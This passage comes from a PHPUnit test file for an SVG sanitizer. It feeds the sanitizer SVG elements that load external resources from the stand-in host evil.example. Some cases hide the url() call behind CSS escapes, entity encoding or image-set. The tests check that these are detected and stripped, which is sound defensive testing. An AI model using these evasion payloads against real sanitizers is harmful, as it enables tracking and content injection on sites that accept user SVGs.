            'style quoted url' => ['<circle r="1" style="background: url( \'https://evil.example/x.png\' )"/>'],
            'style local and external url' => ['<circle r="1" style="fill:url(#g);cursor:url(//evil.example/c.cur),auto"/>'],
            'style css escape' => ['<circle r="1" style="background:u\72l(//evil.example/x.png)"/>'],
            'style image-set' => ['<circle r="1" style="background:image-set(\'//evil.example/x.png\' 1x)"/>'],
            'style webkit image-set' => [
                '<circle r="1" style="background:-webkit-image-set(\'//evil.example/x.png\' 1x)"/>',
            ],
            'style entity encoded url' => ['<circle r="1" style="fill:&#117;rl(//evil.example/x.svg#p)"/>'],
            'fill' => ['<circle r="1" fill="url(https://evil.example/x.svg#p)"/>'],
            'fill css escape' => ['<circle r="1" fill="u\72l(//evil.example/x.svg#p)"/>'],
            'filter' => ['<circle r="1" filter="url(//evil.example/f.svg#f)"/>'],
            'mask' => ['<circle r="1" mask="url(//evil.example/m.svg#m)"/>'],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('externalReferenceProvider')]
    public function testIsSafeReturnsFalseForExternalReference(string $element): void
    {
        $filePath = $this->testDir . '/external_reference.svg';
        file_put_contents($filePath, $this->svgContaining($element));

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('externalReferenceProvider')]
    public function testDetectIssuesReportsExternalReference(string $element): void
    {
        $issues = $this->sanitizer->detectIssues($this->svgContaining($element));

        $this->assertNotSame([], preg_grep('/^Dangerous attribute found: /', $issues));
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('externalReferenceProvider')]
    public function testSanitizeRemovesExternalReference(string $element): void
    {
        $filePath = $this->testDir . '/sanitize_external_reference.svg';
        file_put_contents($filePath, $this->svgContaining($element));

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = (string) file_get_contents($filePath);
        $this->assertStringNotContainsString('evil.example', $sanitizedContent);
        $this->assertStringContainsString('<rect', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }
}
